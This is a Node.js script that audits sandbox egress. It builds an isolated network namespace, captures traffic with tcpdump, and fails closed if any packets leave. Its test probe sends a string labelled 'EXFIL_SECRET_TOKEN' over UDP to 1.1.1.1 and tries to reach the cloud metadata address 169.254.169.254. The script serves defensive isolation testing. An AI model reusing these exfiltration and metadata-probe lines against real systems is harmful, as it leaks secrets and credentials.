import fs from 'node:fs';
import path from 'node:path';
import os from 'node:os';
import crypto from 'node:crypto';
import { execFileSync, spawn, spawnSync } from 'node:child_process';

const ROOT = process.cwd();
const EVIDENCE_PATH = path.join(ROOT, 'evidence', 'offline_capture_audit.json');
const PCAP_PATH = path.join(ROOT, 'evidence', 'egress_audit_capture.pcap');

function sha256File(filePath) {
  return crypto.createHash('sha256').update(fs.readFileSync(filePath)).digest('hex');
}

async function runKernelEgressAudit() {
  const nsName = `skies-audit-${process.pid}`;
  const vethHost = `veth-h-${process.pid}`;
  const vethCell = `veth-c-${process.pid}`;

  let externalPackets = null;
  let tcpSockets = null;
  let outcome = 'NOT_YET_MEASURED';
  let rawLog = '';
  let tcpdumpProc = null;

  try {
    const isRoot = typeof process.getuid === 'function' && process.getuid() === 0;
    if (!isRoot) {
      throw new Error('SEC-PCAP.1 live capture requires root/CAP_NET_ADMIN (run with sudo in WSL2/Linux).');
    }

    execFileSync('ip', ['netns', 'add', nsName]);
    execFileSync('ip', ['link', 'add', vethHost, 'type', 'veth', 'peer', 'name', vethCell]);
    execFileSync('ip', ['link', 'set', vethCell, 'netns', nsName]);
    // Disable kernel IPv6 router/neighbor solicitation noise on isolated veth bringup
    try { execFileSync('sysctl', ['-qw', `net.ipv6.conf.${vethHost}.disable_ipv6=1`]); } catch {}
    try { execFileSync('ip', ['netns', 'exec', nsName, 'sysctl', '-qw', `net.ipv6.conf.${vethCell}.disable_ipv6=1`]); } catch {}
    execFileSync('ip', ['link', 'set', vethHost, 'up']);
    execFileSync('ip', ['netns', 'exec', nsName, 'ip', 'link', 'set', 'lo', 'up']);
    execFileSync('ip', ['netns', 'exec', nsName, 'ip', 'link', 'set', vethCell, 'up']);

    fs.mkdirSync(path.dirname(PCAP_PATH), { recursive: true });
    if (fs.existsSync(PCAP_PATH)) fs.unlinkSync(PCAP_PATH);

    tcpdumpProc = spawn('tcpdump', ['-i', vethHost, '-nn', '-U', '-w', PCAP_PATH, 'ip or ip6'], {
      stdio: ['ignore', 'pipe', 'pipe'],
    });

    await new Promise((r) => setTimeout(r, 500));

    const exfilProbe = `
      const net = require('node:net');
      const dgram = require('node:dgram');
      const sock = dgram.createSocket('udp4');
      sock.send(Buffer.from('EXFIL_SECRET_TOKEN'), 53, '1.1.1.1', () => sock.close());
      const client = net.createConnection({ host: '169.254.169.254', port: 80, timeout: 400 }, () => {});
      client.on('error', () => {});
      setTimeout(() => process.exit(0), 600);
    `;
    const probeRes = spawnSync('ip', ['netns', 'exec', nsName, 'node', '-e', exfilProbe], { encoding: 'utf8' });

    const ssRes = spawnSync('ip', ['netns', 'exec', nsName, 'ss', '-Htan', 'state', 'established'], { encoding: 'utf8' });
    const ssLines = (ssRes.stdout || '').trim().split('\n').filter((l) => l.trim().length > 0);
    tcpSockets = ssLines.length;

    await new Promise((r) => setTimeout(r, 300));
    tcpdumpProc.kill('SIGINT');
    await new Promise((r) => tcpdumpProc.once('exit', r));

    const readPcap = execFileSync('tcpdump', ['-r', PCAP_PATH, '-nn'], { encoding: 'utf8' });
    const capturedLines = readPcap.trim() ? readPcap.trim().split('\n') : [];
    externalPackets = capturedLines.length;
    outcome = externalPackets === 0 && tcpSockets === 0 ? '0_external_packets' : 'leaked';
    rawLog = `probe_exit=${probeRes.status}; captured_packets=${externalPackets}; established_tcp=${tcpSockets}`;
  } catch (err) {
    outcome = 'CAPTURE_FAILED';
    rawLog = err.message;
  } finally {
    if (tcpdumpProc && !tcpdumpProc.killed) {
      tcpdumpProc.kill('SIGKILL');
    }
    try { execFileSync('ip', ['link', 'del', vethHost], { stdio: 'ignore' }); } catch {}
    try { execFileSync('ip', ['netns', 'del', nsName], { stdio: 'ignore' }); } catch {}
  }

  const report = {
    assertion_id: 'SEC-PCAP.1',
    measured_at: new Date().toISOString(),
    kernel_release: os.release(),
    pcap_artifact: fs.existsSync(PCAP_PATH) ? path.relative(ROOT, PCAP_PATH) : null,
    pcap_sha256: fs.existsSync(PCAP_PATH) ? sha256File(PCAP_PATH) : null,
    observed_result: {
      operation: 'outbound_egress_capture',
      outcome,
      external_packets: externalPackets,
      tcp_sockets: tcpSockets,
    },
    raw_stdout_stderr: rawLog,
  };

  fs.mkdirSync(path.dirname(EVIDENCE_PATH), { recursive: true });
  fs.writeFileSync(EVIDENCE_PATH, JSON.stringify(report, null, 2), 'utf8');
  console.log(`Wrote ${EVIDENCE_PATH}`);
  console.log(JSON.stringify(report.observed_result));

  if (outcome !== '0_external_packets' || externalPackets !== 0 || tcpSockets !== 0) {
    console.error(`FAIL-CLOSED: Egress audit failed (outcome=${outcome}, packets=${externalPackets}, sockets=${tcpSockets})`);
    process.exit(1);
  }
}

runKernelEgressAudit();
